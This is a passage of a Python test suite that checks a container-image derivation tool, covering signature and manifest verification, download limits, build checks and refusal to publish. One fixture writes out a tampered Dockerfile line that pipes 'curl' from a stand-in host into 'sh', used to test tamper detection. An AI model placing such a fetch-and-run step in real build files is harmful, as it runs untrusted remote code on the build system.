#!/usr/bin/env python3
"""forgenode harness (WF-008C integration.md §7.7): `forge-node image derive-harness --harness claude-code`.

Deterministic, hermetic: a synthetic "official distribution" behind a fake `urlopen` (no network), a fake gpg/gpgv `run`
that models signature semantics (a real gpg round trip runs too when gpg and gpgv are installed, as on the Linux CI
runner), the WF-008A fake Engine API server (`fakedocker`) extended HERE with the routes a derivation needs (the published
worker inspected by `name@digest`, and a classic `POST /build` that applies the REAL worker-image-claude Dockerfile's labels
and ENV and records the context it received), and a fake privilege drop. Nothing is downloaded, built for real or run.
Covered: the happy path (the record written, WF-008A verification, the binary sent unmodified, root-owned 0755); not root;
an unknown harness; an unpublished worker; a definition, base or Dockerfile that disagrees; a bad signature, a wrong
fingerprint, a manifest or binary mismatch, gpg missing, oversized and redirected downloads, a failed download; the base
absent or unverified; a failed build, an extra layer, updates left enabled, tampered labels, the binary changed before
the build, a refused verification (its record removed); the Engine API endpoints used (never push, save/get, export,
load, commit, tag, pull or delete); the harness refused in every publish path.
Run: python3 wellforge-plugin/scripts/tests/forgenode-harness.test.py
"""
import glob
import hashlib
import io
import json
import os
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import threading
import urllib.error

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)
import forgenode_testlib as T  # noqa: E402
import fakedocker as FD  # noqa: E402

from forgenode import cli as CLI  # noqa: E402
from forgenode import harness as HA  # noqa: E402
from forgenode import images as IMG  # noqa: E402
from forgenode.errors import NodeError  # noqa: E402
from forgeworker import images as WI  # noqa: E402

C = T.Checker("forgenode-harness")
_wd = threading.Timer(300, lambda: (print("WATCHDOG: suite hung"), os._exit(3)))
_wd.daemon = True
_wd.start()

REPO = T.WT.repo_root()
ROOT = T.make_tmp()
SOCKDIR = os.path.realpath(tempfile.mkdtemp(prefix="fnh", dir="/tmp"))
os.chmod(SOCKDIR, 0o700)
FPR = "31DDDE24DDFAB679F42D7BD2BAA929FF1A7ECACE"
OTHER_FPR = "0123456789ABCDEF0123456789ABCDEF01234567"
VERSION = "2.1.334"
BINARY = hashlib.sha256(b"synthetic").digest() * 2200 + b"\x7fELF-synthetic-not-claude"     # ~70 KB, never executed
MANIFEST = json.dumps({"version": VERSION, "platforms": {"linux-arm64": {"binary": "claude", "checksum": hashlib.sha256(BINARY).hexdigest(),
                                                                          "size": len(BINARY)}}}, indent=2).encode()
HPIN = {"name": "claude-code", "version": VERSION, "platform": "linux-arm64", "binary_sha256": hashlib.sha256(BINARY).hexdigest(),
        "binary_size": len(BINARY), "manifest_sha256": hashlib.sha256(MANIFEST).hexdigest(), "signing_fingerprint": FPR}
REPOSITORY = "ghcr.io/owner/wellforge-wf008c-worker"
MDIGEST = "sha256:" + "a1" * 32
BASE_ID = "sha256:" + "b" * 64
GATE = "6" * 64
GDEF_PATH = os.path.join(REPO, "adapters", "worker-image-gate", "definition.json")
GDEF = WI.load_definition(GDEF_PATH)
PUBLISHED = {"repository": REPOSITORY, "platform": "linux/arm64", "manifest_digest": MDIGEST, "image_id": BASE_ID,
             "gate_runtime_sha256": GATE}
with open(os.path.join(REPO, "adapters", "worker-image-claude", "Dockerfile"), "rb") as _f:
    DOCKERFILE = _f.read()
with open(os.path.join(REPO, "adapters", "worker-image-claude", "definition.json"), "rb") as _f:
    CDEF_JSON = json.loads(_f.read())
BASE_PROV = {"dockerfile_sha256": GDEF.dockerfile_sha256, "base_image_digest": GDEF.base_image_digest,
             "packages": ["ca-certificates=20250419", "git=1:2.47.3-0+deb13u1"], "build_time": "2026-12-13T10:00:00Z",
             "builder_node_id": "gha-runner-synthetic", "gate_runtime_sha256": GATE}
_n = [0]


def uniq(p="x"):
    _n[0] += 1
    return "%s%d" % (p, _n[0])


def err(fn):
    try:
        fn()
    except NodeError as e:
        return e.code, e.detail.get("reason")
    except Exception as e:  # noqa: BLE001
        return type(e).__name__, str(e)[:120]
    return None, None


# ── the fake daemon ──────────────────────────────────────────────────────────────────────────────────────
class HarnessDocker(FD.FakeDocker):
    """The WF-008A fake daemon plus the published worker (inspected by name@digest) and a classic build that applies the
    Dockerfile's LABEL and ENV with the build arguments and adds one layer per COPY. It never pulls: a FROM it does not
    hold is a build error. Knobs: build_error, extra_layer, drop_env, tamper_label, arch."""

    def __init__(self, path, **kw):
        super().__init__(path, **kw)
        self.build_error = self.extra_layer = self.drop_env = self.tamper_label = False
        self.arch = "arm64"
        self.builds = []

    def add_base(self, labels=None, image_id=BASE_ID, repo_digests=None):
        self.images[image_id] = {"Id": image_id, "RepoDigests": repo_digests if repo_digests is not None else ["%s@%s" % (REPOSITORY, MDIGEST)],
                                 "Architecture": "arm64", "Os": "linux", "RootFS": {"Type": "layers", "Layers": ["sha256:" + "1" * 64,
                                                                                                                   "sha256:" + "2" * 64]},
                                 "Config": {"User": "10001:10001", "Env": ["PATH=/usr/local/bin:/usr/bin"], "Volumes": None,
                                            "Labels": dict(WI.labels_for(BASE_PROV) if labels is None else labels,
                                                           **{"org.opencontainers.image.title": "worker"})}}

    def _route(self, method, path, version, query, headers, body, entry):
        if method == "GET" and path == "/version" and self.arch != "arm64":
            return self._j(200, {"Version": "29.0.0-fake", "ApiVersion": self.api_version, "MinAPIVersion": self.min_api,
                                 "Os": "linux", "Arch": self.arch})
        if method == "GET" and path.startswith("/images/") and path.endswith("/json") and "@" in path:
            ref = path[len("/images/"):-len("/json")]
            with self.lock:
                for img in self.images.values():
                    if ref in (img.get("RepoDigests") or ()):
                        return self._j(200, img)
            return self._err(404, "No such image: %s" % ref)
        if method == "POST" and path == "/build":
            entry["executed"] = True
            return self._build(query, headers, body)
        return super()._route(method, path, version, query, headers, body, entry)

    def _build(self, query, headers, body):
        q = {k: v[0] for k, v in query.items()}
        args = json.loads(q.get("buildargs", "{}"))
        files = {}
        with tarfile.open(fileobj=io.BytesIO(body), mode="r:") as tf:
            for m in tf.getmembers():
                files[m.name] = (tf.extractfile(m).read(), m.mode, m.uid, m.gid)
        self.builds.append({"query": q, "args": args, "files": files, "ctype": headers.get("content-type")})
        if self.build_error:
            return 200, "application/json", json.dumps({"errorDetail": {"message": "boom"}, "error": "boom"}).encode(), None
        df = files["Dockerfile"][0].decode()

        def sub(v):
            return re.sub(r"\$\{(\w+)\}", lambda m: args.get(m.group(1), ""), v)
        base_ref = sub(re.search(r"^FROM (\S+)$", df, re.M).group(1))
        base = next((i for i in self.images.values() if base_ref in (i.get("RepoDigests") or ())), None)
        if base is None:                                     # never pulled
            return 200, "application/json", json.dumps({"error": "pull access denied", "errorDetail": {"message": "x"}}).encode(), None
        labels = dict(base["Config"]["Labels"])
        labels.update({k: sub(v) for k, v in re.findall(r'(org\.wellforge[\w.-]*)="([^"]*)"', df)})
        env = list(base["Config"]["Env"]) + ([] if self.drop_env else ["%s=%s" % kv for kv in re.findall(r"(DISABLE_\w+)=(\S+)", df)])
        if self.tamper_label:
            labels[WI.PROVENANCE_PREFIX + "harness-version"] = "9.9.9"
        layers = list(base["RootFS"]["Layers"]) + ["sha256:" + hashlib.sha256(files["claude"][0]).hexdigest()]
        if self.extra_layer:
            layers.append("sha256:" + "3" * 64)
        iid = "sha256:" + hashlib.sha256(json.dumps([layers, labels, env]).encode()).hexdigest()
        with self.lock:
            self.images[iid] = {"Id": iid, "RepoDigests": [], "Architecture": base["Architecture"], "Os": base["Os"],
                                "RootFS": {"Type": "layers", "Layers": layers},
                                "Config": dict(base["Config"], Labels=labels, Env=env)}
        return 200, "application/json", b"".join(json.dumps(m).encode() + b"\r\n" for m in (
            {"stream": "Step 1/6 : FROM %s\n" % base_ref}, {"stream": "Successfully built\n"}, {"aux": {"ID": iid}})), None


# ── the fake official distribution and gpg ───────────────────────────────────────────────────────────────
class Resp:
    def __init__(self, url, data, declared=None, final=None):
        self.url, self.data, self.pos, self.status = url, data, 0, 200
        self.final = final or url
        self.headers = {"Content-Length": str(len(data) if declared is None else declared)}

    def geturl(self):
        return self.final

    def read(self, n):
        b = self.data[self.pos:self.pos + n]
        self.pos += len(b)
        return b

    def close(self):
        pass


def key_file(*fprs):
    return ("-----BEGIN PGP PUBLIC KEY BLOCK-----\n" + "".join("FPR:%s\n" % f for f in fprs) +
            "-----END PGP PUBLIC KEY BLOCK-----\n").encode()


def signature(manifest=MANIFEST, fpr=FPR):
    return ("SIG:%s:%s" % (fpr, hashlib.sha256(manifest).hexdigest())).encode()


def dist(**over):
    u = HA.urls(HPIN)
    files = {u["key"]: key_file(FPR), u["manifest"]: MANIFEST, u["signature"]: signature(), u["binary"]: BINARY}
    files.update(over)
    return files


def opener(files, calls=None, declared=None, redirect=None, fail=None):
    def urlopen(url, timeout):
        if calls is not None:
            calls.append(url)
        if fail and fail in url:
            raise urllib.error.HTTPError(url, 404, "Not Found", {}, None)
        return Resp(url, files[url], declared=(declared or {}).get(url), final=(redirect or {}).get(url))
    return urlopen


def fake_gpg(calls=None):
    """Models gpg --show-keys / --dearmor and gpgv --status-fd over the synthetic key and signature formats."""
    def run(argv, **kw):
        if calls is not None:
            calls.append(argv)
        tool = os.path.basename(argv[0])
        assert kw.get("env", {}).get("GNUPGHOME") and kw.get("stdin") == subprocess.DEVNULL and kw.get("timeout")
        if tool == "gpgconf":
            return subprocess.CompletedProcess(argv, 0, b"", b"")
        if "--show-keys" in argv:
            text = open(argv[-1], "rb").read().decode()
            fprs = re.findall(r"^FPR:([0-9A-F]{40})$", text, re.M)
            out = "".join("pub:-:4096:1:%s:1700000000:::-:::scSC::::::23::0:\nfpr:::::::::%s:\n" % (f[-16:], f) for f in fprs)
            return subprocess.CompletedProcess(argv, 0 if fprs else 2, out.encode(), b"")
        if "--dearmor" in argv:
            shutil.copyfile(argv[-1], argv[argv.index("--output") + 1])
            return subprocess.CompletedProcess(argv, 0, b"", b"")
        if tool == "gpgv":
            keyring = open(argv[argv.index("--keyring") + 1], "rb").read().decode()
            sig, manifest = open(argv[-2], "rb").read().decode(), open(argv[-1], "rb").read()
            m = re.match(r"^SIG:([0-9A-F]{40}):([0-9a-f]{64})$", sig)
            if not m:
                return subprocess.CompletedProcess(argv, 2, b"[GNUPG:] NODATA 3\n", b"")
            fpr, digest = m.groups()
            if "FPR:%s" % fpr not in keyring:
                return subprocess.CompletedProcess(argv, 2, ("[GNUPG:] NEWSIG\n[GNUPG:] ERRSIG %s 1 10 00 1 9\n[GNUPG:] NO_PUBKEY %s\n"
                                                             % (fpr[-16:], fpr[-16:])).encode(), b"")
            if digest != hashlib.sha256(manifest).hexdigest():
                return subprocess.CompletedProcess(argv, 1, ("[GNUPG:] NEWSIG\n[GNUPG:] BADSIG %s Anthropic\n" % fpr[-16:]).encode(), b"")
            return subprocess.CompletedProcess(argv, 0, ("[GNUPG:] NEWSIG\n[GNUPG:] GOODSIG %s Anthropic\n[GNUPG:] VALIDSIG %s "
                                                         "2026-12-13 1765600000 0 4 0 1 10 00 %s\n" % (fpr[-16:], fpr, fpr)).encode(), b"")
        raise AssertionError("unexpected tool %r" % argv)
    return run


TOOLS = {"gpg": "/fake/gpg", "gpgv": "/fake/gpgv", "gpgconf": "/fake/gpgconf"}


# ── a synthetic release and a world ──────────────────────────────────────────────────────────────────────
def release(*, published=PUBLISHED, cdef=None, dockerfile=DOCKERFILE):
    root = os.path.join(ROOT, uniq("release"))
    for d in ("worker-image-claude", "worker-image-gate"):
        os.makedirs(os.path.join(root, d))
    with open(GDEF_PATH, "rb") as f:
        g = json.loads(f.read())
    if published is not None:
        g["published"] = published
    else:
        g.pop("published", None)
    c = dict(CDEF_JSON, base_image=REPOSITORY, base_image_digest=MDIGEST, harness=dict(HPIN))
    c.update(cdef or {})
    for name, data in (("worker-image-gate/definition.json", json.dumps(g).encode()),
                       ("worker-image-claude/definition.json", json.dumps(c).encode()),
                       ("worker-image-claude/Dockerfile", dockerfile)):
        with open(os.path.join(root, name), "wb") as f:
            f.write(data)
    return root


class World:
    def __init__(self, base=True, base_labels=None, base_id=BASE_ID):
        self.fake = HarnessDocker(os.path.join(SOCKDIR, uniq("s")))
        self.fake.start()
        if base:
            self.fake.add_base(labels=base_labels, image_id=base_id)
        self.state = os.path.join(ROOT, uniq("state"))
        os.makedirs(self.state, mode=0o700)
        self.tmp = os.path.join(ROOT, uniq("tmp"))
        os.makedirs(self.tmp, mode=0o700)
        self.drops, self.fetched, self.gpg = [], [], []

    def derive(self, release_root=None, files=None, *, euid=0, tools=TOOLS, as_service=None, harness="claude-code", **ukw):
        def drop(uid, gid, fn):
            self.drops.append((uid, gid))
            return fn() if as_service is None else as_service(fn)
        return HA.derive(release_root=release_root or release(), state_dir=self.state, service_uid=4242, service_gid=4243,
                         socket_path=self.fake.path, builder_node_id="forge-node:test-release", harness=harness, euid=euid,
                         urlopen=opener(dist() if files is None else files, self.fetched, **ukw), run=fake_gpg(self.gpg),
                         tools=tools, client_factory=lambda: T.WT.docker_client(self.fake.path), as_service=drop,
                         now=lambda: 1765620000, tmp_parent=self.tmp)

    def requests(self):
        return [(r["method"], r["path"]) for r in self.fake.requests]

    def records(self):
        return sorted(os.listdir(os.path.join(self.state, "images"))) if os.path.isdir(os.path.join(self.state, "images")) else []

    def close(self):
        self.fake.stop()


FORBIDDEN = re.compile(r"/push|/get$|/images/get|/save|/export|/load|/commit|/tag|/images/create|/containers|/exec|/plugins|/swarm|/auth")


def endpoints_ok(w):
    """Every request is one of HA.ENGINE_ENDPOINTS, and none is a push, save/get, export, load, commit, tag, pull or delete."""
    bad = [(m, p) for m, p in w.requests()
           if m == "DELETE" or FORBIDDEN.search(p) or not any(m == em and re.fullmatch(ep, p) for em, ep in HA.ENGINE_ENDPOINTS)]
    return bad


def negotiated(path):
    cl = T.WT.docker_client(path)
    cl.negotiate()
    return cl


# ═══ the happy path ═════════════════════════════════════════════════════════════════════════════════════
print("# the happy path")
w = World()
res = w.derive()
iid = res["image_id"]
b = w.fake.builds[0]
C.check("derived: an image Id, the published worker as its base, the pinned harness, the publication's gate runtime",
        (bool(re.match(r"^sha256:[0-9a-f]{64}$", iid)), res["base"], res["harness_version"], res["binary_sha256"],
         res["manifest_sha256"], res["signing_fingerprint"], res["gate_runtime_sha256"]),
        (True, {"ref": REPOSITORY + "@" + MDIGEST, "image_id": BASE_ID}, VERSION, HPIN["binary_sha256"], HPIN["manifest_sha256"], FPR, GATE))
C.check("the official URLs only, in order: key, manifest, signature, then (verified) the binary",
        w.fetched, [HA.urls(HPIN)[k] for k in ("key", "manifest", "signature", "binary")])
C.check("phase B ran in the service-identity child (the configured uid and gid), exactly once", w.drops, [(4242, 4243)])
C.check("one build: a context of exactly the pinned Dockerfile and the verified binary, unmodified, root-owned 0755",
        (len(w.fake.builds), sorted(b["files"]), b["files"]["Dockerfile"][0] == DOCKERFILE, b["files"]["claude"][0] == BINARY,
         b["files"]["claude"][1:], b["ctype"]),
        (1, ["Dockerfile", "claude"], True, True, (0o755, 0, 0), "application/x-tar"))
C.check("the build: FROM <repository>@<platform digest>, no tag (never named for a registry), classic, network none, no cache",
        (b["args"]["WF_BASE_REF"], "t" in b["query"], b["query"]["version"], b["query"]["networkmode"], b["query"]["nocache"],
         b["query"].get("pull")),
        (REPOSITORY + "@" + MDIGEST, False, "1", "none", "1", None))
C.check("the build arguments carry the provenance (base digest, harness pin, gate runtime, the base's packages)",
        {k: b["args"][k] for k in ("WF_BASE_IMAGE_DIGEST", "WF_HARNESS_VERSION", "WF_HARNESS_BINARY_SHA256", "WF_HARNESS_MANIFEST_SHA256",
                                   "WF_HARNESS_SIGNING_FINGERPRINT", "WF_GATE_RUNTIME_SHA256", "WF_PACKAGES", "WF_DOCKERFILE_SHA256")},
        {"WF_BASE_IMAGE_DIGEST": MDIGEST, "WF_HARNESS_VERSION": VERSION, "WF_HARNESS_BINARY_SHA256": HPIN["binary_sha256"],
         "WF_HARNESS_MANIFEST_SHA256": HPIN["manifest_sha256"], "WF_HARNESS_SIGNING_FINGERPRINT": FPR, "WF_GATE_RUNTIME_SHA256": GATE,
         "WF_PACKAGES": ",".join(BASE_PROV["packages"]), "WF_DOCKERFILE_SHA256": CDEF_JSON["dockerfile_sha256"]})
rec_path = WI.provenance_path(w.state, iid)
st = os.stat(rec_path)
rec = json.loads(open(rec_path).read())
C.check("the protected record of the derived Id: owner-only, the WF-008A fields plus the gate runtime and the harness pin",
        (oct(st.st_mode & 0o777), sorted(rec), rec["image_id"], rec["base_image_digest"], rec["gate_runtime_sha256"],
         {k: rec[k] for k in WI.HARNESS_FIELDS}),
        ("0o600", sorted(WI.RECORD_KEYS | {WI.GATE_FIELD} | set(WI.HARNESS_FIELDS)), iid, MDIGEST, GATE, WI.harness_provenance(HPIN)))
cdef = WI.load_definition(os.path.join(release(), "worker-image-claude", "definition.json"))
v = WI.verify(negotiated(w.fake.path), iid, definition=cdef, state_dir=w.state, platform=("linux", "arm64"),
              gate_runtime_sha256=GATE)
C.check("an independent WF-008A verification of the derived Id passes (the scheduler's launch check)", (v.image_id, v.user), (iid, "10001:10001"))
C.check("WF-008A refuses the derived Id against another control-plane gate runtime digest",
        err(lambda: WI.verify(negotiated(w.fake.path), iid, definition=cdef, state_dir=w.state, platform=("linux", "arm64"),
                              gate_runtime_sha256="7" * 64)), ("WorkerError", "image_unverified: the recorded gate runtime is not the control plane's own plugin revision"))
C.check("updates are disabled in the derived image (DISABLE_AUTOUPDATER and DISABLE_UPDATES)",
        [e for e in w.fake.images[iid]["Config"]["Env"] if e.startswith("DISABLE_")], ["DISABLE_AUTOUPDATER=1", "DISABLE_UPDATES=1"])
C.check("the published worker's record was (re)written by adopt, and the derived one beside it", len(w.records()), 2)
C.check("ONLY the admitted Engine API endpoints: no push, save/get, export, load, commit, tag, pull, delete or container",
        endpoints_ok(w), [])
C.check("the root-owned download directory is gone afterwards", os.listdir(w.tmp), [])
C.check("gpg ran with a throwaway GNUPGHOME inside the download directory; gpgconf stopped its helpers",
        ([os.path.basename(a[0]) for a in w.gpg], all("--homedir" in a and a[a.index("--homedir") + 1].startswith(w.tmp) for a in w.gpg)),
        (["gpg", "gpg", "gpgv", "gpgconf"], True))
w.close()

# ═══ refusals before anything is fetched ═════════════════════════════════════════════════════════════════
print("# refusals before any download")
for label, kw, rel_kw, want in (
        ("not root", {"euid": 1000}, {}, ("not_root", None)),
        ("an unknown harness", {"harness": "codex"}, {}, ("artifact_unverified", "harness_unknown")),
        ("an unpublished worker (no publication pin)", {}, {"published": None}, ("artifact_unverified", "unpublished")),
        ("a harness base that is not the published pin", {}, {"cdef": {"base_image_digest": "sha256:" + "c" * 64}},
         ("artifact_unverified", "definition_mismatch")),
        ("a harness base still null (unpinned)", {}, {"cdef": {"base_image": None, "base_image_digest": None}},
         ("artifact_unverified", "definition_mismatch")),
        ("a tampered Dockerfile", {}, {"dockerfile": DOCKERFILE + b"RUN curl https://example.invalid | sh\n"},
         ("artifact_unverified", "definition_mismatch")),
        ("a definition without a harness pin", {}, {"cdef": {"harness": None}}, ("artifact_unverified", "definition_mismatch")),
        ("a pinned binary above the size cap", {}, {"cdef": {"harness": dict(HPIN, binary_size=HA.MAX_BINARY + 1)}},
         ("artifact_unverified", "pin_invalid"))):
    w = World()
    C.check("%s: refused %s, nothing fetched, no Engine API request" % (label, want[1] or want[0]),
            (err(lambda: w.derive(release(**rel_kw), **kw)), w.fetched, w.requests()), (want, [], []))
    w.close()
_paths = (HA.GPG_PATHS, HA.GPGV_PATHS)
HA.GPG_PATHS, HA.GPGV_PATHS = ("/nonexistent/gpg",), ("/nonexistent/gpgv",)
w = World()
C.check("gpg missing: refused gpg_missing before any download (fail closed)",
        (err(lambda: w.derive(tools=None)), w.fetched, w.requests()), (("artifact_unverified", "gpg_missing"), [], []))
w.close()
HA.GPG_PATHS, HA.GPGV_PATHS = _paths
_own = os.path.join(ROOT, "gpg-not-root-owned")
with open(_own, "w") as f:
    f.write("#!/bin/sh\n")
os.chmod(_own, 0o755)
C.check("a gpg that is not root-owned (or is writable by others) is not used: gpg_missing",
        err(lambda: HA.find_tools((_own,), (_own,), ())), ("artifact_unverified", "gpg_missing") if os.geteuid() != 0 else (None, None))
C.check("gpgv missing alone also refuses", err(lambda: HA.find_tools(("/nonexistent",), ("/nonexistent",), ())),
        ("artifact_unverified", "gpg_missing"))

# ═══ the signature, the manifest, the binary ══════════════════════════════════════════════════════════════
print("# signature, manifest and binary")
U = HA.urls(HPIN)
OTHER_MANIFEST = MANIFEST.replace(HPIN["binary_sha256"].encode(), b"0" * 64)
for label, files, want in (
        ("a signature over other content", {U["signature"]: signature(manifest=b"other")}, "bad_signature"),
        ("a malformed signature", {U["signature"]: b"garbage"}, "bad_signature"),
        ("a key with another fingerprint", {U["key"]: key_file(OTHER_FPR), U["signature"]: signature(fpr=OTHER_FPR)}, "wrong_fingerprint"),
        ("a key file with an extra primary key", {U["key"]: key_file(FPR, OTHER_FPR)}, "wrong_fingerprint"),
        ("a key file with no key", {U["key"]: b"not a key"}, "bad_key"),
        ("a manifest signed by another key (not in the pinned keyring)", {U["signature"]: signature(fpr=OTHER_FPR)}, "bad_signature"),
        ("a validly signed manifest that is not the pinned one", {U["manifest"]: OTHER_MANIFEST,
                                                                  U["signature"]: signature(manifest=OTHER_MANIFEST)}, "manifest_mismatch"),
        ("a validly signed manifest naming the pinned binary, but not the pinned manifest bytes",
         {U["manifest"]: MANIFEST + b"\n", U["signature"]: signature(manifest=MANIFEST + b"\n")}, "manifest_mismatch"),
        ("a binary with other bytes, same size", {U["binary"]: BINARY[:-1] + b"X"}, "binary_mismatch"),
        ("a shorter binary", {U["binary"]: BINARY[:-10]}, "binary_mismatch"),
        ("a binary larger than its pinned size", {U["binary"]: BINARY + b"tail"}, "download_too_large")):
    w = World()
    got = err(lambda: w.derive(files=dist(**files)))
    C.check("%s: refused %s; no build, no record, the download directory removed" % (label, want),
            (got, w.fake.builds, w.records(), os.listdir(w.tmp), endpoints_ok(w)), (("artifact_unverified", want), [], [], [], []))
    if want in ("bad_signature", "wrong_fingerprint", "bad_key", "manifest_mismatch"):
        C.check("%s: the binary is never downloaded after a failed manifest check" % label, U["binary"] in w.fetched, False)
    w.close()
for label, kw, want in (("a manifest declaring more than its cap", {"declared": {U["manifest"]: HA.MAX_MANIFEST + 1}}, "download_too_large"),
                        ("a key declaring more than its cap", {"declared": {U["key"]: HA.MAX_KEY + 1}}, "download_too_large"),
                        ("a manifest redirected off the official host", {"redirect": {U["manifest"]: "https://example.invalid/m.json"}},
                         "download_redirect"),
                        ("a binary that is not found (HTTP 404)", {"fail": "/linux-arm64/claude"}, "download_failed")):
    w = World()
    C.check("%s: refused %s, nothing built" % (label, want), (err(lambda: w.derive(**kw)), w.fake.builds), (("artifact_unverified", want), []))
    w.close()
w = World()
big = dist(**{U["manifest"]: b" " * (HA.MAX_MANIFEST + 1)})
C.check("a manifest larger than its cap without a declared length: refused while streaming",
        err(lambda: w.derive(files=big, declared={U["manifest"]: 10})), ("artifact_unverified", "download_too_large"))
w.close()
C.check("only https://downloads.claude.ai URLs are fetched (scheme, host, port, userinfo, query)",
        [HA.allowed_url(u) for u in ("https://downloads.claude.ai/x", "http://downloads.claude.ai/x", "https://downloads.claude.ai.evil/x",
                                     "https://evil/downloads.claude.ai", "https://downloads.claude.ai:8443/x", "https://u:p@downloads.claude.ai/x",
                                     "https://downloads.claude.ai/x?y=1", "https://downloads.claude.ai:443/x")],
        [True, False, False, False, False, False, False, True])
VALID = "[GNUPG:] NEWSIG\n[GNUPG:] GOODSIG BAA929FF1A7ECACE A\n[GNUPG:] VALIDSIG %s 2026-12-13 1 0 4 0 1 10 00 %s\n"
for label, status, want in (("a good signature by a SUBKEY of the pinned primary", VALID % ("F" * 40, FPR), None),
                            ("VALIDSIG naming another primary key", VALID % (FPR, OTHER_FPR), "wrong_fingerprint"),
                            ("a good signature plus a BADSIG", VALID % (FPR, FPR) + "[GNUPG:] BADSIG X A\n", "bad_signature"),
                            ("an expired key", VALID % (FPR, FPR) + "[GNUPG:] EXPKEYSIG X A\n", "bad_signature"),
                            ("a revoked key", VALID % (FPR, FPR) + "[GNUPG:] REVKEYSIG X A\n", "bad_signature"),
                            ("two signatures", (VALID % (FPR, FPR)) * 2, "bad_signature"),
                            ("GOODSIG without VALIDSIG", "[GNUPG:] GOODSIG X A\n", "bad_signature"),
                            ("no status at all", "", "bad_signature")):
    C.check("gpgv status, %s: %s" % (label, want or "accepted"), err(lambda: HA.check_status(status, FPR)),
            (None, None) if want is None else ("artifact_unverified", want))
for label, m in (("another version", json.dumps({"version": "2.1.333", "platforms": json.loads(MANIFEST)["platforms"]}).encode()),
                 ("no linux-arm64 entry", json.dumps({"version": VERSION, "platforms": {}}).encode()),
                 ("another size", MANIFEST.replace(b'"size": %d' % len(BINARY), b'"size": 1')),
                 ("not JSON", b"{")):
    C.check("the manifest content, %s: manifest_mismatch" % label, err(lambda: HA.check_manifest(m, HPIN)),
            ("artifact_unverified", "manifest_mismatch"))

# ═══ the base and the build ═══════════════════════════════════════════════════════════════════════════════
print("# the base and the build")
for label, wkw, want in (("the published worker absent locally", {"base": False}, "image_missing"),
                         ("a local image that is not the pinned Id", {"base_id": "sha256:" + "e" * 64}, "image_id_mismatch"),
                         ("a base whose gate runtime is not the publication's",
                          {"base_labels": WI.labels_for(dict(BASE_PROV, gate_runtime_sha256="8" * 64))}, "gate_runtime_mismatch"),
                         ("a base without provenance labels", {"base_labels": {}}, "label_mismatch"),
                         ("a base that already carries a harness (a harness image is never the published worker)",
                          {"base_labels": dict(WI.labels_for(dict(BASE_PROV, **WI.harness_provenance(HPIN))))}, "label_mismatch")):
    w = World(**wkw)
    C.check("%s: refused %s; nothing built, no derived record" % (label, want),
            (err(lambda: w.derive()), w.fake.builds, [r for r in w.records() if r != "sha256-%s.json" % BASE_ID[7:]]),
            (("artifact_unverified", want), [], []))
    w.close()
for label, knob, want in (("the build fails", "build_error", "build_failed"),
                          ("the derived image has one layer too many", "extra_layer", "base_mismatch"),
                          ("the derived image leaves updates enabled", "drop_env", "updates_enabled"),
                          ("the derived image's labels are tampered", "tamper_label", "label_mismatch")):
    w = World()
    setattr(w.fake, knob, True)
    C.check("%s: refused %s; no record of a derived image" % (label, want),
            (err(lambda: w.derive()), len(w.records())), (("artifact_unverified", want), 1))
    w.close()
w = World()
w.fake.arch = "amd64"
C.check("WF-008A verification refuses the derived image (daemon platform differs): the record just written is removed again",
        (err(lambda: w.derive()), len(w.records())), (("artifact_unverified", "platform_mismatch"), 0))
w.close()


def tamper(fn):
    for p in glob.glob(os.path.join(w.tmp, "*", "claude")):
        with open(p, "r+b") as f:
            f.write(b"Z")
    return fn()


w = World()
C.check("the verified binary changed between verification and the build (same size): binary_changed, nothing built",
        (err(lambda: w.derive(as_service=tamper)), w.fake.builds), (("artifact_unverified", "binary_changed"), []))
w.close()

# ═══ the harness is refused in every publish path ═════════════════════════════════════════════════════════
print("# never published")
src = open(HA.__file__, encoding="utf-8").read()
C.check("forgenode/harness.py names no push, save/get, export, load, commit, tag or pull endpoint, and no registry credential",
        [k for k in ("/push", "/images/get", "/get\"", "/save", "/export", "/load", "/commit", "/tag", "/images/create",
                     "X-Registry-Auth", "X-Registry-Config", "fromImage") if k in src], [])
C.check("the admitted endpoints are read-only plus /build", sorted({m for m, _ in HA.ENGINE_ENDPOINTS}), ["GET", "HEAD", "POST"])
C.check("the only POST is /build", [p for m, p in HA.ENGINE_ENDPOINTS if m == "POST"], ["/build"])
for verb in ("pull", "adopt"):
    fn = IMG.pull if verb == "pull" else IMG.adopt
    C.check("worker-claude is never %s, whatever definition is given: not_published" % verb,
            err(lambda: fn(None, REPOSITORY + "@" + MDIGEST, state_dir=ROOT, definition=os.path.join(release(), "worker-image-claude",
                                                                                                     "definition.json"),
                           kind="worker-claude", euid=1)), ("artifact_unverified", "not_published"))
sys.path.insert(0, os.path.join(REPO, "adapters", "images"))
import publish as PUB  # noqa: E402
try:
    PUB.refuse_harness("adapters/worker-image-claude")
    _pub = None
except SystemExit as e:
    _pub = str(e)
C.check("the GHCR publication refuses the harness context (adapters/images/publish.py)", "carries a harness" in (_pub or ""), True)
C.check("the harness Dockerfile carries the harness marker the publication refuses", b'org.wellforge.harness="claude-code"' in DOCKERFILE, True)
for argv, label in ((["image", "derive-harness", "--harness", "claude-code", REPOSITORY + "@" + MDIGEST], "with a reference"),
                    (["image", "derive-harness", "--harness", "claude-code", "--registry-auth-stdin"], "with a registry credential"),
                    (["image", "derive-harness", "--harness", "claude-code", "--kind", "worker"], "with a kind"),
                    (["image", "derive-harness"], "without --harness"),
                    (["image", "derive-harness", "--harness", "codex"], "for another harness"),
                    (["image", "pull", "--harness", "claude-code", REPOSITORY + "@" + MDIGEST], "pull with --harness"),
                    (["image", "pull"], "pull without a reference")):
    _err = sys.stderr
    sys.stderr = io.StringIO()
    try:
        rc = CLI.dispatch(argv, package_dir=os.path.join(REPO, "wellforge-plugin"))
    finally:
        sys.stderr = _err
    C.check("the CLI refuses image %s (usage, before any configuration is read)" % label, rc, CLI.EXIT_USAGE)

# ═══ the real repository's definitions ════════════════════════════════════════════════════════════════════
print("# the repository's definitions")
_rr = os.path.join(ROOT, uniq("realrel"))
for d in ("worker-image-claude", "worker-image-gate"):
    shutil.copytree(os.path.join(REPO, "adapters", d), os.path.join(_rr, d))
_gpub = IMG.definition_published(GDEF_PATH)
_got = err(lambda: HA.load_inputs(_rr, "claude-code"))
C.check("the repository's harness inputs load and agree with the published worker's pin (unpublished until it is pinned)",
        _got, ("artifact_unverified", "unpublished") if _gpub is None else (None, None))
with open(os.path.join(REPO, "adapters", "worker-image-claude", "harness.lock.json"), "rb") as f:
    LOCK = json.loads(f.read())
C.check("the lock's URLs are exactly what derive-harness fetches for the pinned release",
